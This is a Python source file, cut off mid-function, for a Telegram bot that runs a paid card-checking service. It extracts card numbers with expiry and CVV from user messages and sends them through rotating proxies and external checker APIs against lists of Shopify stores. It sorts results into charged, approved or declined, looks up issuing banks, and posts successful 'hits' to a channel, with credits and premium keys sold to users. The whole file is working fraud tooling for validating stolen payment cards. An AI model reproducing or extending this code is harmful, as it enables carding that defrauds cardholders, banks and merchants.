import asyncio
import aiohttp
import aiofiles
import os
import re
import time
import json
import uuid
import html
import random
from datetime import datetime, timedelta, timezone
from urllib.parse import quote, urlparse, parse_qs

from telethon import TelegramClient, events, Button
from telethon.errors.rpcerrorlist import MessageNotModifiedError, FloodWaitError

from config import (
    API_ID, API_HASH, BOT_TOKEN, BOT_NAME, OWNER_NAME, OWNER_USERNAME, OWNER_LINK,
    ADMIN_IDS, HITS_CHANNEL_ID, API_BASE_URL, PROXY_FILE, SITES_FILE,
    MSH_LIMIT, SP_MAX_LIMIT, WHOP_USER_LIMIT, WHOP_ADMIN_LIMIT,
    SP_WORKERS, MSH_WORKERS, API_TIMEOUT, BIN_TIMEOUT, PLANS_TEXT
)
from database import (
    init_db, ensure_user, get_user, is_premium, set_banned,
    add_credits, deduct_credit, add_premium, revoke_premium,
    get_all_users, generate_credit_codes, claim_credit_code,
    generate_access_keys, redeem_access_key
)

API_CONFIG_FILE = "api_config.json"
KEYS_STORE_FILE = "generated_keys.json"
FORCE_JOIN_LINK = "https://t.me/Hunterxshopilogs"
FORCE_JOIN_CHAT = "Hunterxshopilogs"
DIVIDER = "────────────────────────"
SUB_DIV = "· · · · · · · · · · · · · · · ·"
BRAND_TAG = "Hunterxraj4"
LOW_AMOUNT_MIN = 1.0
LOW_AMOUNT_MAX = 10.0
SHARED_WORKERS = 16
IST_OFFSET = timezone(timedelta(hours=5, minutes=30))
_KEYS_LOCK = asyncio.Lock()

for _fn in (PROXY_FILE, SITES_FILE):
    if not os.path.exists(_fn):
        with open(_fn, "w", encoding="utf-8") as _f:
            pass

if not os.path.exists(KEYS_STORE_FILE):
    with open(KEYS_STORE_FILE, "w", encoding="utf-8") as _f:
        json.dump({}, _f)

client = TelegramClient("vortex_session", API_ID, API_HASH)

PENDING_SPLIT = {}
ACTIVE_MSH = {}
ACTIVE_WHOP = {}
VERIFIED_JOINERS = set()
_SITE_IDX = 0
_PROXY_IDX = 0
_API_IDX = 0
_BIN_CACHE = {}
_BAD_SITES = set()
_EDIT_FLOOD_UNTIL = 0.0


def now_ist_str() -> str:
    return datetime.now(IST_OFFSET).strftime("%I:%M:%S %p IST")


def _footer_html() -> str:
    return f"Crafted by <a href='{OWNER_LINK}'>{html.escape(BRAND_TAG)}</a>"


async def safe_edit(
    target,
    text: str,
    buttons=None,
    parse_mode="html",
    link_preview=False,
    fallback_chat_id=None,
    fallback_reply_to=None,
):
    global _EDIT_FLOOD_UNTIL
    now_ts = time.time()

    if now_ts < _EDIT_FLOOD_UNTIL:
        if fallback_chat_id is not None:
            try:
                return await client.send_message(
                    fallback_chat_id,
                    text,
                    buttons=buttons,
                    parse_mode=parse_mode,
                    link_preview=link_preview,
                    reply_to=fallback_reply_to,
                )
            except Exception:
                return None
        return None

    try:
        return await target.edit(text, buttons=buttons, parse_mode=parse_mode, link_preview=link_preview)
    except MessageNotModifiedError:
        return None
    except FloodWaitError as e:
        wait_sec = float(getattr(e, "seconds", 60) or 60)
        _EDIT_FLOOD_UNTIL = time.time() + wait_sec + 2.0
        if fallback_chat_id is not None:
            try:
                return await client.send_message(
                    fallback_chat_id,
                    text,
                    buttons=buttons,
                    parse_mode=parse_mode,
                    link_preview=link_preview,
                    reply_to=fallback_reply_to,
                )
            except Exception:
                return None
        return None
    except Exception:
        return None


# ====================== KEY STORE HELPERS ======================
def _load_keys_store_sync() -> dict:
    if not os.path.exists(KEYS_STORE_FILE):
        return {}
    try:
        with open(KEYS_STORE_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _save_keys_store_sync(data: dict):
    with open(KEYS_STORE_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)


async def save_generated_keys(entries: list[dict]):
    async with _KEYS_LOCK:
        store = _load_keys_store_sync()
        for item in entries:
            k = str(item["key"]).strip().upper()
            store[k] = {
                "days": int(item.get("days", 0)),
                "credits": int(item.get("credits", 0)),
                "claimed": False,
                "claimed_by": None,
                "claimed_at": None,
                "created_at": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S"),
            }
        _save_keys_store_sync(store)


async def redeem_stored_key(uid: int, raw_key: str) -> tuple[bool, str]:
    key = (raw_key or "").strip().upper()
    if not key:
        return False, "Invalid key!"
    async with _KEYS_LOCK:
        store = _load_keys_store_sync()
        entry = store.get(key)
        if not entry:
            return False, "NOT_FOUND"
        if entry.get("claimed"):
            return False, "Key already claimed!"
        days = int(entry.get("days", 0))
        credits = int(entry.get("credits", 0))
        exp_str = ""
        if days > 0:
            exp_str = await add_premium(uid, days)
        if credits > 0:
            await add_credits(uid, credits)
        entry["claimed"] = True
        entry["claimed_by"] = uid
        entry["claimed_at"] = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
        store[key] = entry
        _save_keys_store_sync(store)

    u = await get_user(uid) or {"credits": 0}
    parts_msg = []
    if days > 0:
        parts_msg.append(f"<code>{days}d Premium</code>")
    if credits > 0:
        parts_msg.append(f"<code>+{credits} Credits</code>")
    reward_txt = " + ".join(parts_msg) if parts_msg else "<code>Activated</code>"
    exp_part = f"\n⏳ <b><i>Expiry:</i></b> <code>{html.escape(str(exp_str))} UTC</code>" if exp_str else ""
    return True, f"🎉 <b><i>Key Activated!</i></b> {reward_txt}{exp_part}\n💰 <b><i>Credits:</i></b> <code>{u.get('credits', 0)} Cr</code>"


# ====================== HITS CHANNEL LOG (NAME + PLAN) ======================
def _short_gate_name(gateway: str) -> str:
    gw = (gateway or "Shopify").strip()
    if "shopify" in gw.lower():
        return "Shopify"
    return gw


def _user_role_label(uid: int, plan: str) -> str:
    if is_admin(uid):
        return "[Admin 👑]"
    if plan in ("Premium", "Owner"):
        return "[Premium 💎]"
    return "[Trial 🆓]"


def _user_plan_name(uid: int, plan: str) -> str:
    if is_admin(uid):
        return "Owner"
    if plan in ("Premium", "Owner"):
        return "Premium"
    return "Trial"


def format_hits_channel_log(
    status: str,
    gateway: str,
    response: str,
    price: str,
    currency: str,
    user: dict,
) -> str:
    if status == "Charged":
        header_txt = "💎 <b>CHARGED HIT</b>"
    elif status == "Approved":
        header_txt = "✅ <b>APPROVED HIT</b>"
    else:
        header_txt = "⚡ <b>HIT DISPATCH</b>"

    gate_short = _short_gate_name(gateway)
    price_clean = price if price and price != "-" else "$1.00"
    curr_clean = (currency or "USD").upper()
    resp_clean = re.sub(r"\s*\|\s*API[-_]?\w*", "", str(response or "Unknown"), flags=re.IGNORECASE).strip() or "Unknown"

    uid = user.get("user_id", 0)
    raw_name = (user.get("name") or user.get("username") or "User").strip()
    safe_name = html.escape(raw_name)
    plan_name = html.escape(_user_plan_name(uid, user.get("plan", "Trial")))
    role_lbl = html.escape(_user_role_label(uid, user.get("plan", "Trial")))

    return (
        f"{header_txt}\n"
        f"{DIVIDER}\n"
        f"<b>Gateway</b>  <code>{html.escape(gate_short)} · {html.escape(price_clean)} {html.escape(curr_clean)}</code>\n"
        f"<b>Response</b> <code>{html.escape(resp_clean)}</code>\n"
        f"{SUB_DIV}\n"
        f"<b>Operator</b> {safe_name} <code>{role_lbl}</code>\n"
        f"<b>Tier</b>     <code>{plan_name}</code>"
    )


# ====================== FORCE JOIN CHECK ======================
async def is_user_joined_hits(uid: int) -> bool:
    if is_admin(uid) or uid in VERIFIED_JOINERS:
        return True
    targets = []
    if FORCE_JOIN_CHAT:
        targets.append(FORCE_JOIN_CHAT)
    if HITS_CHANNEL_ID:
        targets.append(HITS_CHANNEL_ID)
    for tgt in targets:
        try:
            perms = await asyncio.wait_for(client.get_permissions(tgt, uid), timeout=4.0)
            if perms and not getattr(perms, "is_banned", False):
                VERIFIED_JOINERS.add(uid)
                return True
        except Exception:
            continue
    return False


def build_force_join_ui(user_name: str):
    safe_name = html.escape(user_name or "Operator")
    text = (
        f"🔒 <b>{html.escape(BOT_NAME)}</b> · <i>Access Required</i>\n"
        f"{DIVIDER}\n"
        f"Hey <b>{safe_name}</b>, join our official channel to unlock commands and live hit logs.\n\n"
        f"<b>Channel</b>  <code>{FORCE_JOIN_LINK}</code>\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [
        [Button.url("Join Official Channel", FORCE_JOIN_LINK)],
        [Button.inline("Verify Membership", b"verify_force_join")]
    ]
    return text, buttons


# ====================== DYNAMIC MULTI-API MANAGER ======================
def _parse_api_list(raw_val) -> list:
    urls = []
    items = raw_val if isinstance(raw_val, list) else re.split(r"[\s,\n]+", str(raw_val or ""))
    for item in items:
        u = item.strip()
        if u.startswith(("http://", "https://")) and u not in urls:
            urls.append(u)
    return urls


def get_api_urls() -> list:
    urls = []
    if os.path.exists(API_CONFIG_FILE):
        try:
            with open(API_CONFIG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    if "api_urls" in data and isinstance(data["api_urls"], list):
                        urls.extend(_parse_api_list(data["api_urls"]))
                    elif data.get("api_base_url"):
                        for u in _parse_api_list(data["api_base_url"]):
                            if u not in urls:
                                urls.append(u)
        except Exception:
            pass
    if not urls and not os.path.exists(API_CONFIG_FILE) and API_BASE_URL:
        urls.extend(_parse_api_list(API_BASE_URL))
    return urls


def get_current_api_url() -> str:
    urls = get_api_urls()
    return f"{len(urls)} endpoint(s) active" if urls else "No API set (use /setapi or /addapi)"


def set_current_api_urls(new_urls: list):
    clean = _parse_api_list(new_urls)
    with open(API_CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump({
            "api_urls": clean,
            "api_base_url": clean[0] if clean else ""
        }, f, indent=2)


def add_api_url(new_url: str) -> list:
    current = get_api_urls()
    for u in _parse_api_list(new_url):
        if u not in current:
            current.append(u)
    set_current_api_urls(current)
    return current


def pick_next_api(api_urls: list = None) -> str:
    global _API_IDX
    pool = api_urls if api_urls is not None else get_api_urls()
    if not pool:
        return ""
    api = pool[_API_IDX % len(pool)]
    _API_IDX += 1
    return api


# ====================== FILE LOADERS & PARSERS ======================
def parse_proxy_line(raw: str) -> dict | None:
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return None
    raw = re.sub(r"^(http|https|socks5|socks4)://", "", raw, flags=re.IGNORECASE)
    m = re.match(r"^([^:@]+):([^@]+)@([^:@]+):(\d+)$", raw)
    if m:
        u, pw, ip, port = m.groups()
        return {"username": u, "password": pw, "ip": ip, "port": port, "raw": f"{u}:{pw}@{ip}:{port}", "url": f"http://{u}:{pw}@{ip}:{port}"}
    m3 = re.match(r"^([^:@]+):(\d+):([^:@]+):([^:@]+)$", raw)
    if m3:
        ip, port, u, pw = m3.groups()
        return {"username": u, "password": pw, "ip": ip, "port": port, "raw": f"{u}:{pw}@{ip}:{port}", "url": f"http://{u}:{pw}@{ip}:{port}"}
    m2 = re.match(r"^([^:@]+):(\d+)$", raw)
    if m2:
        ip, port = m2.groups()
        return {"username": None, "password": None, "ip": ip, "port": port, "raw": f"{ip}:{port}", "url": f"http://{ip}:{port}"}
    return None


def load_proxies() -> list:
    proxies = []
    if not os.path.exists(PROXY_FILE):
        return proxies
    with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            parsed = parse_proxy_line(line)
            if parsed:
                proxies.append(parsed)
    return proxies


def load_sites() -> list:
    sites = []
    for fn in (SITES_FILE, "all_shopify_sites.txt", "shopify_sites_clean.txt"):
        if os.path.exists(fn):
            with open(fn, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    s = line.strip()
                    if s and not s.startswith("#"):
                        if not s.startswith(("http://", "https://")):
                            s = f"https://{s}"
                        if s not in sites:
                            sites.append(s)
    return sites


def pick_next_site(sites: list):
    global _SITE_IDX
    if not sites:
        return None
    good = [s for s in sites if s not in _BAD_SITES]
    pool = good if good else sites
    site = pool[_SITE_IDX % len(pool)]
    _SITE_IDX += 1
    return site


def pick_next_proxy(proxies: list):
    global _PROXY_IDX
    if not proxies:
        return None
    px = proxies[_PROXY_IDX % len(proxies)]
    _PROXY_IDX += 1
    return px


def _make_fast_session(total_timeout: float = 22.0) -> aiohttp.ClientSession:
    eff = max(float(total_timeout), 8.0)
    connector = aiohttp.TCPConnector(
        limit=120,
        limit_per_host=45,
        ttl_dns_cache=600,
        keepalive_timeout=30,
        enable_cleanup_closed=True,
    )
    req_timeout = aiohttp.ClientTimeout(total=eff, connect=6.0, sock_read=max(eff - 4.0, 8.0))
    return aiohttp.ClientSession(connector=connector, timeout=req_timeout)


# ====================== LIVE SITE & PROXY CHECKERS ======================
async def _probe_single_proxy(session: aiohttp.ClientSession, proxy_data: dict, test_url: str = "http://httpbin.org/ip") -> dict:
    t0 = time.time()
    try:
        async with session.get(test_url, proxy=proxy_data["url"], timeout=aiohttp.ClientTimeout(total=8.0, connect=5.0)) as r:
            ms = int((time.time() - t0) * 1000)
            if r.status in (200, 201, 202, 204):
                return {"raw": proxy_data["raw"], "alive": True, "info": f"HTTP {r.status} | {ms}ms"}
            return {"raw": proxy_data["raw"], "alive": False, "info": f"HTTP {r.status} | {ms}ms"}
    except asyncio.TimeoutError:
        return {"raw": proxy_data["raw"], "alive": False, "info": "Timeout"}
    except Exception as e:
        return {"raw": proxy_data["raw"], "alive": False, "info": str(e)[:45]}


async def _probe_single_site(session: aiohttp.ClientSession, site: str) -> dict:
    norm = site.strip()
    if not norm.startswith(("http://", "https://")):
        norm = f"https://{norm}"
    base = norm.rstrip("/")
    t0 = time.time()
    try:
        async with session.get(f"{base}/products.json?limit=1", timeout=aiohttp.ClientTimeout(total=8.0, connect=5.0), allow_redirects=True) as r:
            ms = int((time.time() - t0) * 1000)
            if r.status == 200:
                return {"site": norm, "alive": True, "info": f"Shopify OK (200) | {ms}ms"}
            if r.status in (401, 403, 430):
                return {"site": norm, "alive": True, "info": f"Protected ({r.status}) | {ms}ms"}
        async with session.get(norm, timeout=aiohttp.ClientTimeout(total=8.0, connect=5.0), allow_redirects=True) as r2:
            ms = int((time.time() - t0) * 1000)
            if r2.status < 500:
                return {"site": norm, "alive": True, "info": f"HTTP {r2.status} | {ms}ms"}
            return {"site": norm, "alive": False, "info": f"HTTP {r2.status} | {ms}ms"}
    except asyncio.TimeoutError:
        return {"site": norm, "alive": False, "info": "Timeout"}
    except Exception as e:
        return {"site": norm, "alive": False, "info": str(e)[:45]}


# ====================== CARD PARSING & VALIDATION ======================
def normalize_year(yy: str) -> str:
    yy = yy.strip()
    if len(yy) == 4:
        return yy[2:]
    return yy.zfill(2)


def extract_cards(text: str) -> list:
    if not text:
        return []
    cards, seen = [], set()
    for c, m, y, cv in re.findall(r"(\d{15,16})[\s|/\\:]+(\d{1,2})[\s|/\\:]+(\d{2,4})[\s|/\\:]+(\d{3,4})", text):
        mm, yy = m.zfill(2), normalize_year(y)
        formatted = f"{c}|{mm}|{yy}|{cv}"
        if formatted not in seen:
            seen.add(formatted)
            cards.append(formatted)
    return cards


def luhn_valid(card_num: str) -> bool:
    digits = [int(d) for d in str(card_num) if d.isdigit()][::-1]
    if len(digits) < 13:
        return False
    total = 0
    for i, d in enumerate(digits):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def is_card_expired(mm: str, yy: str) -> bool:
    try:
        month, year = int(mm), int(yy)
        if year < 100:
            year += 2000
        if not (1 <= month <= 12):
            return True
        now = datetime.now(timezone.utc)
        if year < now.year:
            return True
        if year == now.year and month < now.month:
            return True
        return False
    except Exception:
        return True


# ====================== BIN LOOKUP ======================
async def get_bin_info(cc_num: str) -> dict:
    bin6 = cc_num[:6]
    if bin6 in _BIN_CACHE:
        return _BIN_CACHE[bin6]
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=min(BIN_TIMEOUT or 5, 5), connect=3.0)) as session:
            async with session.get(f"https://bins.antipublic.cc/bins/{bin6}") as r:
                if r.status == 200:
                    d = await r.json(content_type=None)
                    if isinstance(d, dict):
                        info = {
                            "brand": (d.get("brand") or "UNKNOWN").upper(),
                            "type": (d.get("type") or "CREDIT").upper(),
                            "level": (d.get("level") or "STANDARD").upper(),
                            "bank": (d.get("bank") or "UNKNOWN BANK").upper(),
                            "country": (d.get("country_name") or "UNKNOWN").upper(),
                            "flag": d.get("country_flag") or "🏳️"
                        }
                        _BIN_CACHE[bin6] = info
                        return info
    except Exception:
        pass
    return {"brand": "UNKNOWN", "type": "CREDIT", "level": "STANDARD", "bank": "UNKNOWN BANK", "country": "UNKNOWN", "flag": "🏳️"}


# ====================== SHOPIFY API & RESPONSE SORTER ======================
SITE_ERROR_KEYWORDS = [
    'r4 token empty', 'payment method is not shopify', 'r2 id empty', 'product id is empty',
    'py id empty', 'clinte token', 'receipt_empty', 'receipt id is empty', 'receipt empty',
    'site requires login', 'failed to get token', 'no valid products', 'no_products', 'not shopify',
    'failed to get checkout', 'failed to detect product', 'failed to create checkout',
    'failed to get proposal data', 'site not supported', 'site error! status: 429',
    'token not found', 'handle is empty', 'payment method identifier is empty',
    'failed to get session token', 'failed to tokenize card', 'no_session_token',
    'no session token', 'no checkout token found', 'checkout token not found',
    'no checkout token', 'checkout token is empty', 'tokenize_fail', 'tokenize fail',
    'tax ammount empty', 'tax amount empty', 'tax amount is empty', 'del ammount empty',
    'site not supported for now', 'payment base card not supported', 'no product found',
    'usage: get /?', 'missing cc', 'missing site', 'invalid cc',
]

PROXY_ERROR_KEYWORDS = ['proxy dead', 'proxy error', 'proxy_error', 'proxy timeout', 'proxy connection failed', 'proxy refused']


def is_site_error(text: str) -> bool:
    if not text:
        return True
    lower = text.lower().strip()
    if any(ok in lower for ok in (
        '3ds', '3d_secure', '3d secure', '3d_redirect', '3d required', '3ds_required',
        'otp', 'charged', 'order_paid', 'order_placed', 'order confirmed', 'order_confirmed',
        'payment successful', 'thank you', 'insufficient_funds', 'insufficient funds',
        'cvc', 'cvv', 'ccn', 'requires_action', 'action_required', 'challenge'
    )):
        return False
    if lower in ('na', 'none', 'null', 'error'):
        return True
    return any(kw in lower for kw in SITE_ERROR_KEYWORDS)


def is_proxy_error(text: str) -> bool:
    if not text:
        return False
    return any(kw in text.lower().strip() for kw in PROXY_ERROR_KEYWORDS)


def extract_gateway_from_api(rj: dict) -> str:
    for key in ('Gateway', 'gateway', 'Gate', 'gate'):
        val = rj.get(key, '')
        if val and str(val).strip() not in ('', '-', 'null', 'None', 'unknown', 'Unknown', 'UNKNOWN'):
            raw_gw = str(val).strip()
            if raw_gw.lower() in ('shopify_payments', 'shopify payments', 'shopify'):
                return 'Shopify Payments'
            return raw_gw
    return 'Shopify Payments'


def parse_price_value(price_str: str) -> float | None:
    if not price_str:
        return None
    m = re.search(r'(\d+(?:\.\d{1,2})?)', str(price_str).replace(",", ""))
    if not m:
        return None
    try:
        return float(m.group(1))
    except Exception:
        return None


def is_low_amount(price_str: str) -> bool:
    val = parse_price_value(price_str)
    if val is None:
        return False
    return LOW_AMOUNT_MIN <= val <= LOW_AMOUNT_MAX


def extract_price_from_api(rj: dict, response_text: str = "") -> tuple[str, str]:
    currency = "USD"
    for ckey in ('Currency', 'currency'):
        cval = rj.get(ckey)
        if cval and str(cval).strip():
            currency = str(cval).strip().upper()
            break

    for key in ('Price', 'price', 'Amount', 'amount', 'Total', 'total', 'CartPrice', 'cart_price', 'value'):
        val = rj.get(key)
        if val is not None and str(val).strip() not in ('', '-', 'None', 'null', '0', '0.0', '0.00', 'N/A', 'na'):
            p_str = str(val).strip().lstrip("$")
            return f"${p_str}", currency

    if isinstance(rj.get("data"), dict):
        for key in ('Price', 'price', 'Amount', 'amount', 'Total', 'total'):
            val = rj["data"].get(key)
            if val is not None and str(val).strip() not in ('', '-', 'None', 'null', '0', '0.0', '0.00', 'N/A', 'na'):
                p_str = str(val).strip().lstrip("$")
                return f"${p_str}", currency

    if response_text:
        m = re.search(r'\$\s?(\d+(?:\.\d{1,2})?)', response_text)
        if m:
            return f"${m.group(1)}", currency
    return "$3.50", currency


def build_api_url(api_endpoint: str, site, cc, proxy_data=None):
    domain = re.sub(r"^https?://", "", str(site or ""), flags=re.IGNORECASE).strip("/")
    base_ep = api_endpoint.split("?", 1)[0].rstrip("/")
    url = f"{base_ep}/?{cc}"
    if proxy_data:
        ip, port = proxy_data['ip'], proxy_data['port']
        un, pw = proxy_data.get('username'), proxy_data.get('password')
        ps = f"{ip}:{port}:{un}:{pw}" if un and pw else f"{ip}:{port}"
        url += f"&proxy={ps}"
    if domain:
        url += f"&site={domain}"
    return url


def classify_response(rj):
    ar = str(
        rj.get('Response')
        or rj.get('response')
        or rj.get('message')
        or rj.get('detail')
        or rj.get('error')
        or ''
    ).strip()
    st = rj.get('Status') if 'Status' in rj else rj.get('status', False)
    st_str = str(st).strip().lower()
    gw = extract_gateway_from_api(rj)
    price, currency = extract_price_from_api(rj, ar)

    if ar.upper() in ('DS_REQUIRED', '3DS', '3D_SECURE', '3DS1', '3DS2', 'CHALLENGE', 'ACTION_REQUIRED', '3DS_REQUIRED'):
        ar = '3DS_REQUIRED'

    rl = ar.lower()
    ch = [
        'order_paid', 'order_placed', 'order confirmed', 'order_confirmed',
        'thank you', 'payment successful', 'order completed', 'charged',
        'order_created', 'succeeded', 'paid'
    ]
    ap = [
        'otp_required', 'otp required', '3d_authentication', '3ds_required',
        '3d required', '3ds', '3d_secure', '3d secure', '3d_redirect',
        'authentication_required', 'requires_action', 'action_required',
        'challenge', 'insufficient_funds', 'insufficient funds',
        'cvc', 'cvv', 'ccn', 'ccn live cvv', 'live', '3ds_required'
    ]
    dc = [
        'generic_decline', 'generic decline', 'do_not_honor', 'do not honor',
        'stolen_card', 'lost_card', 'pickup_card', 'pick_up_card',
        'restricted_card', 'restricted card', 'fraudulent', 'fraud suspected',
        'fraud_suspected', 'expired_card', 'expired card', 'transaction_not_allowed',
        'transaction not allowed', 'card_declined', 'card declined',
        'processor_declined', 'processor declined', 'card_not_supported',
        'card not supported', 'currency_not_supported', 'duplicate_transaction',
        'revocation_of_authorization', 'no_action_taken', 'try_again_later',
        'not_permitted', 'decline', 'your card was declined',
        'payment_intent_authentication_failure', 'avs_check_failed',
        'incorrect number', 'incorrect_number', 'invalid', 'invalid_number',
        'decision_rule_block', 'generic_error', 'payments_proposed_gateway_unavailable'
    ]

    if st_str in ('charged', 'paid', 'order_paid', 'succeeded') or any(k in rl for k in ch):
        return {"Response": ar or "Charged", "Price": price, "Currency": currency, "Gateway": gw, "Status": "Charged"}
    if st_str in ('approved', '3ds', '3ds_required', 'otp_required', 'live', 'action_required') or any(k in rl for k in ap):
        return {"Response": ar or "3DS_REQUIRED", "Price": price, "Currency": currency, "Gateway": gw, "Status": "Approved"}
    if is_site_error(ar) or is_proxy_error(ar):
        return {"Response": ar or "NO_PRODUCTS", "Price": price, "Currency": currency, "Gateway": gw, "Status": "SiteError"}
    if st_str in ('declined', 'decline', 'failed') or any(k in rl for k in dc):
        return {"Response": ar or "Declined", "Price": price, "Currency": currency, "Gateway": gw, "Status": "Declined"}
    if st is True and not any(w in rl for w in ["decline", "denied", "failed", "error", "rejected", "refused", "fraud"]):
        return {"Response": ar or "Approved", "Price": price, "Currency": currency, "Gateway": gw, "Status": "Approved"}
    return {"Response": ar or "Declined", "Price": price, "Currency": currency, "Gateway": gw, "Status": "Declined"}


async def _call_single_api(session: aiohttp.ClientSession, api_url: str, site: str, card: str, proxy_data: dict = None) -> dict:
    url = build_api_url(api_url, site, card, proxy_data)
    per_req_timeout = max(float(API_TIMEOUT or 20), 18.0)
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=per_req_timeout, connect=6.0)) as resp:
            if resp.status != 200:
                return {"Status": "SiteError", "Response": f"HTTP_{resp.status}", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": site}
            raw_txt = await resp.text()
            try:
                rj = json.loads(raw_txt)
            except Exception:
                return {"Status": "SiteError", "Response": "Invalid JSON", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": site}
            if not isinstance(rj, dict):
                return {"Status": "SiteError", "Response": "Empty payload", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": site}
            classified = classify_response(rj)
            classified["card"] = card
            classified["site"] = site
            return classified
    except asyncio.TimeoutError:
        return {"Status": "SiteError", "Response": "Timeout", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": site}
    except Exception as e:
        return {"Status": "SiteError", "Response": str(e)[:60] or "Timeout", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": site}


async def check_shopify_card(
    session: aiohttp.ClientSession,
    card: str,
    sites: list,
    proxies: list,
    max_retries: int = 5,
    prefer_low_amount: bool = False,
) -> dict:
    if not sites:
        return {"Status": "SiteError", "Response": "No sites loaded", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": "-"}
    api_pool = get_api_urls()
    if not api_pool:
        return {"Status": "SiteError", "Response": "No API configured (/setapi)", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": "-"}

    last_res = None
    fallback_valid = None
    good_sites = [s for s in sites if s not in _BAD_SITES]
    retry_cap = max(max_retries, min(len(good_sites) + 2, 7)) if good_sites else max_retries

    for _ in range(retry_cap):
        site = pick_next_site(sites)
        proxy_data = pick_next_proxy(proxies)
        ep = pick_next_api(api_pool)

        res = await _call_single_api(session, ep, site, card, proxy_data)
        if not res:
            continue
        last_res = res

        if res["Status"] != "SiteError":
            if res["Status"] in ("Charged", "Approved") or not prefer_low_amount or is_low_amount(res.get("Price", "")):
                return res
            if not fallback_valid:
                fallback_valid = res
        else:
            r_low = (res.get("Response") or "").lower()
            if any(k in r_low for k in ("no_products", "no valid products", "no product found", "not shopify", "site requires login", "site not supported")):
                _BAD_SITES.add(site)

    return fallback_valid or last_res or {"Status": "SiteError", "Response": "Timeout", "Gateway": "Shopify Payments", "Price": "$3.50", "Currency": "USD", "card": card, "site": "-"}


# ====================== UI FORMATTER ======================
def _user_role_badge(uid: int, plan: str) -> str:
    if is_admin(uid):
        return "[👑 Admin]"
    if plan in ("Premium", "Owner"):
        return "[💎 Premium]"
    return "[🆓 Trial]"


def format_card_result_ui(
    status: str,
    card: str,
    gateway: str,
    response: str,
    price: str,
    currency: str,
    bi: dict,
    user: dict,
) -> str:
    if status == "Charged":
        header_txt = "💎 <b>CHARGED</b>"
    elif status == "Approved":
        header_txt = "✅ <b>APPROVED</b>"
    elif status == "Declined":
        header_txt = "❌ <b>DECLINED</b>"
    else:
        header_txt = "⚠️ <b>GATE ERROR</b>"

    gw_clean = gateway if gateway and gateway != "-" else "Shopify Payments"
    price_clean = price if price and price != "-" else "$3.50"
    curr_clean = (currency or "USD").upper()
    resp_clean = re.sub(r"\s*\|\s*API[-_]?\w*", "", str(response or "Unknown"), flags=re.IGNORECASE).strip() or "Unknown"

    brand = (bi.get("brand") or "UNKNOWN").upper()
    card_type = (bi.get("type") or "CARD").upper()
    bank = (bi.get("bank") or "UNKNOWN BANK").upper()
    country = (bi.get("country") or "UNKNOWN").upper()
    flag = bi.get("flag") or "🏳️"

    uname = html.escape(user.get("username") or user.get("name") or "User")
    role_badge = _user_role_badge(user.get("user_id", 0), user.get("plan", "Trial"))
    ts_ist = now_ist_str()

    return (
        f"{header_txt} · <code>{html.escape(price_clean)} {html.escape(curr_clean)}</code>\n"
        f"{DIVIDER}\n"
        f"<b>Card</b>     <code>{html.escape(card)}</code>\n"
        f"<b>Gateway</b>  <code>{html.escape(gw_clean)}</code>\n"
        f"<b>Response</b> <code>{html.escape(resp_clean)}</code>\n"
        f"{SUB_DIV}\n"
        f"<b>BIN</b>      <code>{html.escape(brand)} · {html.escape(card_type)}</code>\n"
        f"<b>Issuer</b>   <code>{html.escape(bank)}</code>\n"
        f"<b>Region</b>   {flag} <code>{html.escape(country)}</code>\n"
        f"{DIVIDER}\n"
        f"<code>{ts_ist}</code> · <a href='tg://user?id={user.get('user_id', 0)}'>{uname}</a> <code>{role_badge}</code>\n"
        f"{_footer_html()}"
    )


# ====================== ACCESS & FORCE JOIN GUARD ======================
def is_admin(uid: int) -> bool:
    if not uid:
        return False
    if uid in ADMIN_IDS:
        return True
    if os.path.exists("admins.txt"):
        try:
            with open("admins.txt", "r", encoding="utf-8", errors="ignore") as f:
                if str(uid) in f.read().splitlines():
                    return True
        except Exception:
            pass
    return False


async def guard_user(event, enforce_join: bool = True) -> dict | None:
    uid = event.sender_id
    sender = await event.get_sender()
    name = getattr(sender, "first_name", None) or "User"
    username = getattr(sender, "username", None) or ""
    await ensure_user(uid, name, username)
    user = await get_user(uid)
    if not isinstance(user, dict):
        user = {"user_id": uid, "name": name, "username": username, "credits": 0, "plan": "Trial", "banned": 0}
    user["name"] = name
    user["username"] = username
    user.setdefault("credits", 0)
    user.setdefault("plan", "Trial")
    user.setdefault("banned", 0)

    if user["banned"] and not is_admin(uid):
        await event.reply(
            f"🚫 <b><i>{html.escape(BOT_NAME)} // ACCESS DENIED</i></b>\n"
            f"{DIVIDER}\n"
            f"⛔ <b><i>Account suspended on {html.escape(BOT_NAME)}.</i></b>\n"
            f"📩 <b><i>Support:</i></b> <a href='{OWNER_LINK}'><b><i>{html.escape(OWNER_USERNAME)}</i></b></a>\n"
            f"{DIVIDER}\n"
            f"{_footer_html()}",
            parse_mode="html",
            link_preview=False
        )
        return None
    if enforce_join and not is_admin(uid):
        joined = await is_user_joined_hits(uid)
        if not joined:
            fj_text, fj_buttons = build_force_join_ui(name)
            await event.reply(fj_text, buttons=fj_buttons, parse_mode="html", link_preview=False)
            return None
    if is_admin(uid):
        user["credits"] = 9999999
        user["plan"] = "Owner"
    return user


# ====================== /start & INTERACTIVE MENU ======================
def build_start_ui(user: dict):
